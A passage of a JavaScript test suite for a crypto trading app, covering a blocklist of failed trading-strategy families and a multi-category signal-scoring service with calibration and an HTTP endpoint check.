    expect(ids.includes("market-making")).toBe(true);
    expect(ids.includes("momentum-rotation")).toBe(true);
    expect(ids.includes("cointegration-pairs")).toBe(true);
    expect(ids.includes("vol-breakout-regime-timing")).toBe(true);
    expect(ids.includes("coinbase-premium")).toBe(true);
    expect(ids.includes("taker-flow")).toBe(true);
    expect(ids.includes("fomc-drift")).toBe(true);
    expect(ids.includes("calendar-effects")).toBe(true);
    expect(ids.includes("exchange-flow")).toBe(true);
    expect(ids.includes("youtube-dual-thrust")).toBe(true);
    expect(ids.includes("meme-rotation")).toBe(true);
    expect(ids.includes("prediction-markets")).toBe(true);
    expect(ids.includes("options-skew")).toBe(true);
    expect(failedStrategies.families.every((f) => f.status === "BLOCKED")).toBe(true);
    expect(failedStrategies.families.every((f) => f.fingerprint && f.match)).toBe(true);
  });

  it("registry contains all 115 lab failures, numbered 1-115 exactly once, 0 passes", () => {
    expect(failedStrategies.labFailures.length).toBe(115);
    expect(failedStrategies.totals.labFailures).toBe(115);
    expect(failedStrategies.totals.labPasses).toBe(0);
    const nums = failedStrategies.labFailures.map((t) => t.test).sort((a, b) => a - b);
    for (let i = 1; i <= 115; i++) expect(nums[i - 1]).toBe(i);
    const familyIds = new Set(failedStrategies.families.map((f) => f.id));
    expect(failedStrategies.labFailures.every((t) => familyIds.has(t.family))).toBe(true);
    expect(failedStrategies.labFailures.every((t) => t.variant && t.source)).toBe(true);
  });

  it("every family cites real lab tests, and every lab test is cited by a family", () => {
    const real = new Set(failedStrategies.labFailures.map((t) => t.test));
    const cited = new Set();
    for (const family of failedStrategies.families) {
      for (const test of family.labTests) {
        expect(real.has(test)).toBe(true);
        cited.add(test);
      }
    }
    for (const test of real) expect(cited.has(test)).toBe(true);
  });

  // ── Fingerprint matching (no false positives, no rename escape) ──────

  it("bare SMA crossover and bare RSI do NOT match any blocked family", () => {
    const sma = require("./strategies/core/sma-crossover.js");
    const rsi = require("./strategies/core/rsi-strategy.js");
    expect(registry.checkStrategy(sma, "sma-crossover", null)).toBe(null);
    expect(registry.checkStrategy(rsi, "rsi-strategy", null)).toBe(null);
    expect(registry.isBlockedId("sma-crossover")).toBe(false);
    expect(registry.isBlockedId("rsi-strategy")).toBe(false);
  });

  it("fingerprint match fires on indicator tokens alone, with no blocked id or params", () => {
    const mod = {
      info: { name: "Plain Jane", description: "A plain trend strategy", version: "1.0.0", parameters: {} },
      execute: async function smaRsiRegimeAtr() {
        // sma rsi regime atr crossover
        return { signal: "HOLD", confidence: 0, size: 0 };
      },
    };
    const match = registry.checkStrategy(mod, "plain-jane", null);
    expect(match).toBeDefined();
    expect(match.familyId).toBe("trend-4h-btc-eth");
    expect(registry.isBlockedId("validated-trend")).toBe(true);
  });

  it("fingerprint match fires on the parameter signature alone (deep rename)", () => {
    const match = registry.checkStrategy(renamedTrendModule(), "momentum-master-3000", null);
    expect(match).toBeDefined();
    expect(match.familyId).toBe("trend-4h-btc-eth");
    expect(match.reason.includes("parameter signature")).toBe(true);
  });

  // ── Loader enforcement ───────────────────────────────────────────────

  it("loader refuses validated-trend from core/ but still loads rsi and sma", async () => {
    const saved = saveStrategies();
    try {
      await loader.loadStrategiesFromDirectory(loader.corePath, "core");
      expect(loader.getStrategy("validated-trend")).toBe(null);
      expect(loader.getStrategy("rsi-strategy")).toBeDefined();
      expect(loader.getStrategy("sma-crossover")).toBeDefined();
    } finally {
      restoreStrategies(saved);
    }
  });

  it("loader rejects a renamed reintroduction from a directory (same file, different name)", async () => {
    const saved = saveStrategies();
    const tmp = fs.mkdtempSync(path.join(os.tmpdir(), "blocklist-rename-"));
    try {
      const src = fs.readFileSync("./strategies/core/validated-trend.js", "utf8");
      fs.writeFileSync(path.join(tmp, "totally-new-alpha.js"), src);
      await loader.loadStrategiesFromDirectory(tmp, "custom");
      expect(loader.getStrategy("totally-new-alpha")).toBe(null);
    } finally {
      restoreStrategies(saved);
      fs.rmSync(tmp, { recursive: true, force: true });
    }
  });

  it("loader rejects a deep rename (name and description scrubbed, logic kept)", async () => {
    const saved = saveStrategies();
    const tmp = fs.mkdtempSync(path.join(os.tmpdir(), "blocklist-deep-"));
    try {
      const src = fs
        .readFileSync("./strategies/core/validated-trend.js", "utf8")
        .replace(/Validated Trend/g, "Quantum Alpha X")
        .replace(/VALIDATED TREND/g, "QUANTUM ALPHA X");
      fs.writeFileSync(path.join(tmp, "quantum-alpha-x.js"), src);
      await loader.loadStrategiesFromDirectory(tmp, "custom");
      expect(loader.getStrategy("quantum-alpha-x")).toBe(null);
    } finally {
      restoreStrategies(saved);
      fs.rmSync(tmp, { recursive: true, force: true });
    }
  });

  it("loader still loads a legitimate novel strategy", async () => {
    const saved = saveStrategies();
    const tmp = fs.mkdtempSync(path.join(os.tmpdir(), "blocklist-novel-"));
    try {
      fs.writeFileSync(
        path.join(tmp, "bollinger-squeeze.js"),
        "module.exports = { info: { name: 'Bollinger Squeeze', " +
          "description: 'Bollinger band squeeze breakout on daily bars', version: '1.0.0' }, " +
          "async execute() { return { signal: 'HOLD', confidence: 0, size: 0 }; } };",
      );
      await loader.loadStrategiesFromDirectory(tmp, "custom");
      expect(loader.getStrategy("bollinger-squeeze")).toBeDefined();
    } finally {
      restoreStrategies(saved);
      fs.rmSync(tmp, { recursive: true, force: true });
    }
  });

  it("addCustomStrategy rejects blocked content and writes no file", async () => {
    const saved = saveStrategies();
    try {
      const added = await loader.addCustomStrategy("momentum-master-3000", renamedTrendModule());
      expect(added).toBe(false);
      expect(loader.getStrategy("momentum-master-3000")).toBe(null);
      expect(fs.existsSync("./strategies/custom/momentum-master-3000.js")).toBe(false);
    } finally {
      restoreStrategies(saved);
    }
  });

  it("executeStrategy refuses a blocked id even if forced into the map", async () => {
    const saved = saveStrategies();
    try {
      const vt = require("./strategies/core/validated-trend.js");
      loader.strategies.set("forced-vt", {
        ...vt,
        id: "forced-vt",
        type: "custom",
        filePath: "forced",
        loadedAt: new Date(),
      });
      let threw = null;
      try {
        await loader.executeStrategy("forced-vt", risingCandles(40));
      } catch (e) {
        threw = e;
      }
      expect(threw).toBeDefined();
      expect(threw.message.includes("BLOCKED")).toBe(true);
      expect(threw.message.includes("trend-4h-btc-eth")).toBe(true);
    } finally {
      restoreStrategies(saved);
    }
  });

  it("executeStrategy still runs a legitimate loaded strategy", async () => {
    const saved = saveStrategies();
    try {
      await loader.loadStrategiesFromDirectory(loader.corePath, "core");
      const result = await loader.executeStrategy("rsi-strategy", risingCandles(40));
      expect(result.signal).toBe("SELL");
      expect(typeof result.confidence).toBe("number");
    } finally {
      restoreStrategies(saved);
    }
  });

  // ── Provenance + non-loader code ─────────────────────────────────────

  it("validated-trend verdict is BLOCKED with reasoning, matching the trend family", () => {
    const verdict = registry.getProvenance("validated-trend");
    expect(verdict).toBeDefined();
    expect(verdict.verdict).toBe("BLOCKED");
    expect(verdict.matchedFamily).toBe("trend-4h-btc-eth");
    expect(Array.isArray(verdict.reasoning)).toBe(true);
    expect(verdict.reasoning.length).toBeGreaterThan(0);
    expect(failedStrategies.provenance["validated-trend"].verdict).toBe("BLOCKED");
    // The other core strategies are explicitly NOT blocked, with reasons.
    expect(registry.getProvenance("rsi-strategy").verdict).toBe("NOT_BLOCKED");
    expect(registry.getProvenance("sma-crossover").verdict).toBe("NOT_BLOCKED");
  });

  it("cross-DEX arb is recorded as blocked non-loader code, outside loader enforcement", () => {
    const entries = registry.getNonLoaderCode();
    expect(entries.length).toBe(1);
    expect(entries[0].id).toBe("cross-dex-arb");
    expect(entries[0].status).toBe("BLOCKED");
    expect(entries[0].files.includes("cross-dex-arb-scanner.js")).toBe(true);
    expect(entries[0].files.includes("arb-risk-engine.js")).toBe(true);
    expect(entries[0].files.includes("services/ArbitrageEngine.js")).toBe(true);
    expect(entries[0].enforcement.includes("NOT covered by the strategy loader")).toBe(true);
  });
});

// ── Phase 5 test snippet (merge into tests.js) ─────────────────────────
// Standalone describe block for the Super Signal Intelligence Engine
// (Phase 5, audit §8.5). Written to be pasted into tests.js as-is: it uses
// the suite's own describe/it/expect (expect has NO .not) and requires its
// modules inside the block, like the Phase 3 and Phase 6 blocks. Do NOT
// edit tests.js to add these — the coordinator merges this file.

describe("Phase 5 — Super Signal Intelligence Engine", () => {
  const fs = require("fs");
  const path = require("path");
  const { SuperSignalService, CATEGORIES, DEFAULT_THRESHOLDS } = require("./services/SuperSignalService.js");
  const Calibration = require("./services/SignalCalibration.js");

  // Synthetic candles: closes + a fixed 0.2% high/low spread per bar.
  function candlesFrom(closes, opts) {
    opts = opts || {};
    const spread = opts.spread != null ? opts.spread : 0.002;
    const out = { open: [], high: [], low: [], close: closes.slice(), timestamp: [] };
    for (let i = 0; i < closes.length; i++) {
      const c = closes[i];
      out.open.push(c);
      out.high.push(c * (1 + spread));
      out.low.push(c * (1 - spread));
      out.timestamp.push(1700000000000 + i * 3600000);
    }
    if (opts.volume) out.volume = opts.volume.slice();
    return out;
  }
  const risingCloses = () => { const c = []; for (let i = 0; i < 40; i++) c.push(100 + i * 0.8); return c; };

  function det(id, name, category, direction, confidence) {
    return { id, name, asset: "BTC", category, direction, magnitude: 1, confidence, timestamp: 1700000000000, provenance: "trade-arena:matrix:" + id, horizon: "24h", reliability: 1 };
  }

  // A fresh matrix with the given firing detectors (registry/counts omitted
  // where the service does not read them).
  function matrixWith(detectors, regime) {
    return { status: "fresh", regime: regime || "BULL", regimeConfidence: 0.7, detectors: detectors || [], counts: { total: 28, firing: (detectors || []).length } };
  }

  // Monte Carlo-shaped simulation: base scenario only (the SSIE reads
  // upsideProb / downsideProb / terminalReturn.std / percentiles).
  function simWith(upside, downside, std, p5, p95) {
    return {
      kind: "monte-carlo-simulation",
      scenarios: { base: { upsideProb: upside, downsideProb: downside, terminalReturn: { std: std == null ? 0.08 : std, percentiles: { p5: p5 == null ? -0.10 : p5, p50: 0.02, p95: p95 == null ? 0.16 : p95 } } } },
    };
  }

  // 180 rising 4h candles — enough for the real matrix + real Monte Carlo.
  function mcCandles() {
    const closes = [60000];
    let seed = 99;
    const next = () => { seed = (seed * 1103515245 + 12345) % 2147483648; return seed / 2147483648; };
    for (let i = 1; i < 180; i++) closes.push(closes[i - 1] * Math.exp(0.0005 + 0.012 * (next() * 2 - 1)));
    return {
      close: closes,
      high: closes.map((c) => c * 1.005),
      low: closes.map((c) => c * 0.995),
      timestamp: closes.map((_, i) => 1700000000000 + i * 14400000),
    };
  }

  function fullSnapshot(overrides) {
    const base = {
      spot: { status: "fresh", value: { price: 60000 }, source: "coingecko-cache", fetchedAt: 1700000000000 },
      funding: { status: "fresh", value: { rate: 0.002, per: "8h" }, source: "okx", fetchedAt: 1700000000000 },
      openInterest: { status: "fresh", value: { oiUsd: 1000000000, oi: 16000 }, source: "okx", fetchedAt: 1700000000000 },
      orderbook: {
        status: "fresh",
        value: {
          mid: 60000, spreadBps: 3.3, bestBid: 59990, bestAsk: 60010,
          bids: [[59990, 10], [59980, 1]], asks: [[60010, 1], [60020, 1]],
        },
        source: "binance-us", fetchedAt: 1700000000000,
      },
      liquidations: { status: "fresh", value: { count: 12, totalUsd: 500000, longUsd: 400000, shortUsd: 100000 }, source: "okx", fetchedAt: 1700000000000 },
    };
    return { ...base, ...(overrides || {}) };
  }

  // ── Starting weights + configurability ───────────────────────────────

  it("starting weights match the brief's 8-category table and sum to 1", () => {
    const svc = new SuperSignalService();
    const w = svc.getStartingWeights();
    expect(w.priceMomentum).toBe(0.15);
    expect(w.liquidityOrderFlow).toBe(0.20);
    expect(w.derivativesLeverage).toBe(0.15);
    expect(w.volatilityPhysics).toBe(0.10);
    expect(w.whaleOnChain).toBe(0.10);
    expect(w.sentimentNews).toBe(0.10);
    expect(w.macroCrossMarket).toBe(0.10);
    expect(w.simulationForecasts).toBe(0.10);
    const sum = Object.values(w).reduce((a, b) => a + b, 0);
    expect(sum).toBeCloseTo(1, 9);
    expect(CATEGORIES.length).toBe(8);
    expect(DEFAULT_THRESHOLDS.longScore).toBe(0.60);
  });

  it("weights are configurable via constructor options; unknown ids are ignored, negative weights throw", () => {
    const svc = new SuperSignalService({ weights: { priceMomentum: 0.5, liquidityOrderFlow: 0.5, noSuchCategory: 99 } });
    expect(svc.getStartingWeights().priceMomentum).toBe(0.5);
    expect(svc.getStartingWeights().liquidityOrderFlow).toBe(0.5);
    expect(svc.getStartingWeights().noSuchCategory).toBeUndefined();
    expect(svc.getStartingWeights().derivativesLeverage).toBe(0.15);
    expect(() => new SuperSignalService({ weights: { priceMomentum: -1 } })).toThrow("non-negative");
    expect(new SuperSignalService({ thresholds: { longScore: 0.5 } }).thresholds.longScore).toBe(0.5);
  });

  // ── Unavailable categories ───────────────────────────────────────────

  it("categories with no feed are weight 0, listed as unavailable with a reason — never faked", () => {
    const svc = new SuperSignalService();
    const r = svc.assess({ symbol: "BTC", matrix: matrixWith([]), simulation: simWith(0.5, 0.5, 0.08, -0.1, 0.16) });
    const byId = {};
    r.categories.forEach((c) => { byId[c.id] = c; });
    ["whaleOnChain", "sentimentNews", "macroCrossMarket"].forEach((id) => {
      expect(byId[id].available).toBe(false);
      expect(byId[id].effectiveWeight).toBe(0);
      expect(byId[id].score).toEqual({ bullish: 0, bearish: 0, neutral: 1 });
      expect(typeof byId[id].reason).toBe("string");
      expect(byId[id].reason.includes("no ")).toBe(true);
    });
    expect(r.unavailable.map((u) => u.id)).toEqual(["whaleOnChain", "sentimentNews", "macroCrossMarket"]);
    // Effective weights renormalise over the 5 available categories and sum to 1.
    const effSum = Object.values(r.effectiveWeights).reduce((a, b) => a + b, 0);
    expect(effSum).toBeCloseTo(1, 9);
    expect(r.effectiveWeights.priceMomentum).toBeCloseTo(0.15 / 0.70, 9);
    expect(r.effectiveWeights.liquidityOrderFlow).toBeCloseTo(0.20 / 0.70, 9);
    expect(r.effectiveWeights.simulationForecasts).toBeCloseTo(0.10 / 0.70, 9);
  });

  it("a missing simulation makes simulation/forecasts unavailable (weight 0, listed) instead of failing the assessment", () => {
    const svc = new SuperSignalService();
    const r = svc.assess({ symbol: "BTC", matrix: matrixWith([det("higher_highs", "Higher Highs", "Price structure", "LONG", 0.8)]), simulation: null });
    const simCat = r.categories.find((c) => c.id === "simulationForecasts");
    expect(simCat.available).toBe(false);
    expect(simCat.effectiveWeight).toBe(0);
    expect(r.unavailable.map((u) => u.id).includes("simulationForecasts")).toBe(true);
    expect(r.inputs.simulationSupplied).toBe(false);
    expect(r.expectedNetReturn.value).toBe(null);
    expect(r.forecastUncertainty.value).toBe(null);
    expect(r.assessment).toBe("HOLD");
  });

  // ── Category scoring ─────────────────────────────────────────────────

  it("matrix detectors score their category by direction x confidence; silence is neutral, one detector cannot reach 1.0", () => {
    const svc = new SuperSignalService();
    const bull = svc.assess({
      symbol: "BTC",
      matrix: matrixWith([
        det("higher_highs", "Higher Highs", "Price structure", "LONG", 0.9),
        det("rsi_bullish", "RSI Bullish", "Momentum", "LONG", 0.9),
      ]),
      simulation: null,
    });
    const pm = bull.categories.find((c) => c.id === "priceMomentum");
    // Two 0.9-confidence LONG detectors: bull = 1.8/2.8, neutral = 1/2.8.
    expect(pm.score.bullish).toBeCloseTo(1.8 / 2.8, 9);
    expect(pm.score.bearish).toBe(0);
    expect(pm.score.neutral).toBeCloseTo(1 / 2.8, 9);
    // A single detector: shrinkage prior caps it below 1.0.
    const one = svc.assess({ symbol: "BTC", matrix: matrixWith([det("higher_highs", "Higher Highs", "Price structure", "LONG", 0.9)]), simulation: null });
    expect(one.categories.find((c) => c.id === "priceMomentum").score.bullish).toBeLessThan(1);
    expect(one.categories.find((c) => c.id === "priceMomentum").score.bullish).toBeCloseTo(0.9 / 1.9, 9);
    // No detectors anywhere: every available category is neutral.
    const quiet = svc.assess({ symbol: "BTC", matrix: matrixWith([]), simulation: null });
    quiet.categories.filter((c) => c.available).forEach((c) => {
      expect(c.score).toEqual({ bullish: 0, bearish: 0, neutral: 1 });
    });
  });

  it("simulation category reads Monte Carlo upside/downside; the agent vote blends 50/50 and is ignored without a simulation", () => {
    const svc = new SuperSignalService();
    const base = svc.assess({ symbol: "BTC", matrix: matrixWith([]), simulation: simWith(0.8, 0.2, 0.08, -0.1, 0.16) });
    const simCat = base.categories.find((c) => c.id === "simulationForecasts");
    expect(simCat.score.bullish).toBeCloseTo(0.8, 9);
    expect(simCat.score.bearish).toBeCloseTo(0.2, 9);
    expect(simCat.source).toBe("monte-carlo");
    // A LONG vote at conviction 0.6 blends with the 0.8/0.2 sim: bull (0.8+0.6)/2.
    const voted = svc.assess({ symbol: "BTC", matrix: matrixWith([]), simulation: simWith(0.8, 0.2, 0.08, -0.1, 0.16), agentVote: { direction: "LONG", conviction: 0.6 } });
    const vCat = voted.categories.find((c) => c.id === "simulationForecasts");
    expect(vCat.score.bullish).toBeCloseTo(0.7, 9);
    expect(vCat.score.bearish).toBeCloseTo(0.1, 9);
    expect(vCat.source).toBe("monte-carlo + agent-vote");
    expect(voted.inputs.agentVoteSupplied).toBe(true);
    // A vote with no simulation does not resurrect the category.
    const voteOnly = svc.assess({ symbol: "BTC", matrix: matrixWith([]), simulation: null, agentVote: { direction: "LONG", conviction: 0.9 } });
    expect(voteOnly.categories.find((c) => c.id === "simulationForecasts").available).toBe(false);
    expect(() => svc.assess({ symbol: "BTC", matrix: matrixWith([]), simulation: simWith(0.5, 0.5, 0.08, -0.1, 0.16), agentVote: { direction: "UP", conviction: 0.5 } })).toThrow("LONG, SHORT or HOLD");
    expect(() => svc.assess({ symbol: "BTC", matrix: matrixWith([]), simulation: simWith(0.5, 0.5, 0.08, -0.1, 0.16), agentVote: { direction: "LONG", conviction: 1.5 } })).toThrow("[0, 1]");
  });

  // ── Fail-closed inputs ───────────────────────────────────────────────

  it("assess throws on a non-fresh matrix and on a missing symbol — never a guessed assessment", () => {
    const svc = new SuperSignalService();
    expect(() => svc.assess({ symbol: "BTC", matrix: { status: "unavailable", detectors: [] } })).toThrow("unavailable");
    expect(() => svc.assess({ symbol: "BTC", matrix: null })).toThrow("unavailable");
    expect(() => svc.assess({ symbol: "", matrix: matrixWith([]) })).toThrow("symbol is required");
  });

  // ── Assessment thresholds ────────────────────────────────────────────

  it("assessment thresholds: broad bullish agreement -> LONG, broad bearish -> SHORT, mixed -> HOLD, silence -> NO-TRADE", () => {
    const svc = new SuperSignalService();
    const bullDets = [
      det("higher_highs", "Higher Highs", "Price structure", "LONG", 0.9),
      det("rsi_bullish", "RSI Bullish", "Momentum", "LONG", 0.9),
      det("macd_bullish", "MACD Bullish", "Momentum", "LONG", 0.9),
      det("orderbook_imbalance", "Orderbook Imbalance", "Liquidity", "LONG", 0.9),
      det("volume_spike", "Volume Spike", "Order flow", "LONG", 0.9),
      det("oi_collapse", "OI Collapse", "Derivatives", "LONG", 0.9),
      det("atr_contraction", "ATR Contraction", "Volatility", "LONG", 0.9),
    ];
    const longR = svc.assess({ symbol: "BTC", matrix: matrixWith(bullDets), simulation: simWith(0.9, 0.1, 0.08, -0.1, 0.16), agentVote: { direction: "LONG", conviction: 0.9 } });
    expect(longR.assessment).toBe("LONG");
    expect(longR.scores.bullish).toBeGreaterThanOrEqual(0.60);
    const shortDets = bullDets.map((d) => ({ ...d, direction: d.direction === "LONG" ? "SHORT" : d.direction }));
    const shortR = svc.assess({ symbol: "BTC", matrix: matrixWith(shortDets), simulation: simWith(0.1, 0.9, 0.08, -0.1, 0.16), agentVote: { direction: "SHORT", conviction: 0.9 } });
    expect(shortR.assessment).toBe("SHORT");
    expect(shortR.scores.bearish).toBeGreaterThanOrEqual(0.60);
    // Mixed: bulls in price/momentum, bears in derivatives — neither side reaches 0.60.
    const mixed = svc.assess({
      symbol: "BTC",
      matrix: matrixWith([
        det("higher_highs", "Higher Highs", "Price structure", "LONG", 0.8),
        det("rsi_bullish", "RSI Bullish", "Momentum", "LONG", 0.7),
        det("funding_extreme", "Funding Extreme", "Derivatives", "SHORT", 0.9),
        det("liquidation_cluster_long", "Long Liquidation Cluster", "Derivatives", "SHORT", 0.8),
      ]),
      simulation: simWith(0.5, 0.5, 0.08, -0.1, 0.16),
    });
    expect(mixed.assessment).toBe("HOLD");
    // Silence everywhere: NO-TRADE, not a HOLD on nothing.
    const quiet = svc.assess({ symbol: "BTC", matrix: matrixWith([]), simulation: null });
    expect(quiet.assessment).toBe("NO-TRADE");
    expect(quiet.scores).toEqual({ bullish: 0, bearish: 0, neutral: 1, note: quiet.scores.note });
  });

  // ── Scores vs probabilities ──────────────────────────────────────────

  it("scores and probabilities are distinct fields: uncalibrated is flagged, calibrated comes from a fit", () => {
    const svc = new SuperSignalService();
    const r = svc.assess({ symbol: "BTC", matrix: matrixWith([det("higher_highs", "Higher Highs", "Price structure", "LONG", 0.8)]), simulation: simWith(0.6, 0.4, 0.08, -0.1, 0.16) });
    expect(r.probabilities.calibrated).toBe(false);
    expect(r.probabilities.method).toBe("uncalibrated-identity");
    expect(r.probabilities.long).toBe(r.scores.bullish);
    expect(r.probabilities.short).toBe(r.scores.bearish);
    expect(r.probabilities.hold).toBe(r.scores.neutral);
    expect(r.calibration.calibrated).toBe(false);
    // Fit on synthetic labelled data (seeded, non-separable so the fit stays sane).
    let seed = 7;
    const next = () => { seed = (seed * 1103515245 + 12345) % 2147483648; return seed / 2147483648; };
    const longSamples = [];
    for (let i = 0; i < 60; i++) {
      const s = 0.2 + (0.6 * i) / 59;
      longSamples.push({ score: s, outcome: next() < s ? 1 : 0 });
    }
    svc.fitCalibration(longSamples, null, "logistic");
    expect(svc.getCalibrationStatus().calibrated).toBe(true);
    const r2 = svc.assess({ symbol: "BTC", matrix: matrixWith([det("higher_highs", "Higher Highs", "Price structure", "LONG", 0.8)]), simulation: simWith(0.6, 0.4, 0.08, -0.1, 0.16) });
    expect(r2.probabilities.calibrated).toBe(true);
    expect(r2.probabilities.method.includes("logistic")).toBe(true);
    expect(r2.probabilities.long + r2.probabilities.short + r2.probabilities.hold).toBeCloseTo(1, 9);
    expect(r2.probabilities.long).toBeGreaterThanOrEqual(0);
    expect(r2.probabilities.long).toBeLessThanOrEqual(1);
    // Scores are unchanged by calibration — only the probabilities move.
    expect(r2.scores.bullish).toBe(r.scores.bullish);
  });

  // ── Calibration module ───────────────────────────────────────────────

  it("logistic fit is monotone and beats the base rate; isotonic steps are non-decreasing", () => {
    let seed = 11;
    const next = () => { seed = (seed * 1103515245 + 12345) % 2147483648; return seed / 2147483648; };
    const samples = [];
    for (let i = 0; i < 100; i++) {
      const s = i / 99;
      samples.push({ score: s, outcome: next() < s ? 1 : 0 });
    }
    const log = Calibration.fitLogistic(samples);
    expect(log.method).toBe("logistic");
    expect(log.n).toBe(100);
    expect(log.fitted).toBe(true);
    expect(Calibration.predict(log, 0.9)).toBeGreaterThan(Calibration.predict(log, 0.1));
    expect(log.logLoss).toBeLessThan(0.6931); // better than the coin-flip base rate
    const iso = Calibration.fitIsotonic(samples);
    expect(iso.method).toBe("isotonic");
    expect(iso.points.length).toBeGreaterThan(1);
    for (let i = 1; i < iso.points.length; i++) {
      expect(iso.points[i].prob).toBeGreaterThanOrEqual(iso.points[i - 1].prob);
    }
    expect(Calibration.predict(iso, 0.9)).toBeGreaterThanOrEqual(Calibration.predict(iso, 0.1));
  });

  it("calibration fit throws on too few samples and on single-class samples — nothing is fitted", () => {
    expect(() => Calibration.fitLogistic([{ score: 0.5, outcome: 1 }])).toThrow("at least 10");
    expect(() => Calibration.fitIsotonic(Array.from({ length: 12 }, (_, i) => ({ score: i / 11, outcome: 1 })))).toThrow("both outcomes");
    expect(() => Calibration.predict({ fitted: false }, 0.5)).toThrow("unfitted");
    const svc = new SuperSignalService();
    expect(() => svc.fitCalibration([{ score: 0.5, outcome: 1 }], null)).toThrow("at least 10");
    expect(svc.getCalibrationStatus().calibrated).toBe(false);
    expect(() => svc.fitCalibration(null, null, "weird")).toThrow("logistic or isotonic");
  });

  // ── Expected net return + uncertainty ────────────────────────────────

  it("expected net return is a flagged heuristic (lean x MC spread), never a measured expectancy", () => {
    const svc = new SuperSignalService();
    const r = svc.assess({ symbol: "BTC", matrix: matrixWith([det("higher_highs", "Higher Highs", "Price structure", "LONG", 0.8)]), simulation: simWith(0.7, 0.3, 0.10, -0.12, 0.18) });
    expect(r.expectedNetReturn.validated).toBe(false);
    expect(r.expectedNetReturn.method).toBe("score-heuristic");
    expect(r.expectedNetReturn.scale).toBe(0.10);
    expect(r.expectedNetReturn.value).toBeCloseTo((r.scores.bullish - r.scores.bearish) * 0.10, 9);
    expect(r.expectedNetReturn.note.includes("Not a measured expectancy")).toBe(true);
    expect(r.forecastUncertainty.value).toBeCloseTo(0.30, 9); // p95 - p5
    expect(r.forecastUncertainty.monteCarloSpread).toBeCloseTo(0.30, 9);
    expect(typeof r.forecastUncertainty.categoryDisagreement.bullishStd).toBe("number");
  });

  // ── Adaptive weighting ───────────────────────────────────────────────

  it("adaptive weighting is dormant with no history and moves only after >= 20 labelled outcomes", () => {
    const svc = new SuperSignalService();
    expect(svc.getAdaptation().dormant).toBe(true);
    expect(svc.getAdaptation().perCategory.priceMomentum.factor).toBe(1);
    // Only priceMomentum leans LONG in this assessment; the rest are neutral.
    const assessment = svc.assess({ symbol: "BTC", matrix: matrixWith([det("higher_highs", "Higher Highs", "Price structure", "LONG", 0.8)]), simulation: null });
    for (let i = 0; i < 19; i++) svc.recordOutcome(assessment, "LONG");
    expect(svc.getAdaptation().dormant).toBe(true);
    expect(svc.getAdaptation().perCategory.priceMomentum.factor).toBe(1);
    svc.recordOutcome(assessment, "LONG"); // 20th labelled outcome
    const adapt = svc.getAdaptation();
    expect(adapt.dormant).toBe(false);
    expect(adapt.perCategory.priceMomentum.hitRate).toBe(1);
    expect(adapt.perCategory.priceMomentum.factor).toBeCloseTo(1.5, 9); // 0.5 + 1.0
    expect(adapt.perCategory.liquidityOrderFlow.factor).toBe(1); // neutral: never scored
    // The adapted weight actually rises in the next assessment. (No
    // simulation here, so 4 categories are available: raw total after the
    // 1.5x factor is 0.225 + 0.20 + 0.15 + 0.10 = 0.675.)
    const after = svc.assess({ symbol: "BTC", matrix: matrixWith([det("higher_highs", "Higher Highs", "Price structure", "LONG", 0.8)]), simulation: null });
    expect(after.effectiveWeights.priceMomentum).toBeGreaterThan(assessment.effectiveWeights.priceMomentum);
    expect(after.effectiveWeights.priceMomentum).toBeCloseTo(0.225 / 0.675, 9);
    expect(() => svc.recordOutcome(assessment, "FLAT")).toThrow("LONG or SHORT");
    expect(() => svc.recordOutcome(null, "LONG")).toThrow("assess() result");
  });

  // ── Evidence ─────────────────────────────────────────────────────────

  it("supporting/conflicting evidence splits on the assessed direction; HOLD lists directional detectors as the conflict", () => {
    const svc = new SuperSignalService();
    const bullDets = [
      det("higher_highs", "Higher Highs", "Price structure", "LONG", 0.9),
      det("rsi_bullish", "RSI Bullish", "Momentum", "LONG", 0.9),
      det("macd_bullish", "MACD Bullish", "Momentum", "LONG", 0.9),
      det("orderbook_imbalance", "Orderbook Imbalance", "Liquidity", "LONG", 0.9),
      det("volume_spike", "Volume Spike", "Order flow", "LONG", 0.9),
      det("oi_collapse", "OI Collapse", "Derivatives", "LONG", 0.9),
      det("atr_contraction", "ATR Contraction", "Volatility", "LONG", 0.9),
      det("funding_extreme", "Funding Extreme", "Derivatives", "SHORT", 0.9),
    ];
    const longR = svc.assess({ symbol: "BTC", matrix: matrixWith(bullDets), simulation: simWith(0.9, 0.1, 0.08, -0.1, 0.16) });
    expect(longR.assessment).toBe("LONG");
    expect(longR.supportingEvidence.map((e) => e.id).includes("higher_highs")).toBe(true);
    expect(longR.conflictingEvidence.map((e) => e.id)).toEqual(["funding_extreme"]);
    expect(longR.supportingEvidence[0].provenance).toBe("trade-arena:matrix:higher_highs");
    const holdR = svc.assess({
      symbol: "BTC",
      matrix: matrixWith([
        det("higher_highs", "Higher Highs", "Price structure", "LONG", 0.8),
        det("funding_extreme", "Funding Extreme", "Derivatives", "SHORT", 0.9),
        det("bollinger_squeeze", "Bollinger Squeeze", "Volatility", "NEUTRAL", 0.5),
      ]),
      simulation: simWith(0.5, 0.5, 0.08, -0.1, 0.16),
    });
    expect(holdR.assessment).toBe("HOLD");
    // The neutral Bollinger squeeze AND the perfectly balanced (0.5/0.5)
    // Monte Carlo both support holding; the directional detectors conflict.
    expect(holdR.supportingEvidence.map((e) => e.id)).toEqual(["bollinger_squeeze", "monte-carlo-base"]);
    expect(holdR.conflictingEvidence.map((e) => e.id).includes("higher_highs")).toBe(true);
    expect(holdR.conflictingEvidence.map((e) => e.id).includes("funding_extreme")).toBe(true);
  });

  // ── HTTP endpoint ────────────────────────────────────────────────────

  it("GET /api/market/ssie/:symbol returns 200 end-to-end through the real matrix + Monte Carlo + SSIE", async () => {
    const app = require("./server.js");
    const origRegime = app.regimeService;
    const origFeed = app.dataFeedService;
    const origSsie = app.ssieService;
    const srv = app.listen(0);
    await new Promise((resolve) => srv.once("listening", resolve));
    const base = "http://127.0.0.1:" + srv.address().port;
    try {
      const fakeRegime = { getCandles: async () => ({ candles: mcCandles(), source: "fake", degraded: false }) };
      const fakeFeed = {
        requireFresh: () => ({ ok: true, detail: "spot fresh" }),
        getSnapshot: async () => fullSnapshot(),
      };
      app.setRegimeService(fakeRegime);
      app.setDataFeedService(fakeFeed);
      app.setSuperSignalService(new SuperSignalService());
      const r = await fetch(base + "/api/market/ssie/BTC");
      expect(r.status).toBe(200);
      const body = await r.json();
      expect(body.success).toBe(true);
      const s = body.ssie;
      expect(s.kind).toBe("super-signal");
      expect(s.symbol).toBe("BTC");
      expect(["LONG", "SHORT", "HOLD", "NO-TRADE"].includes(s.assessment)).toBe(true);
      expect(s.scores.bullish + s.scores.bearish + s.scores.neutral).toBeCloseTo(1, 9);
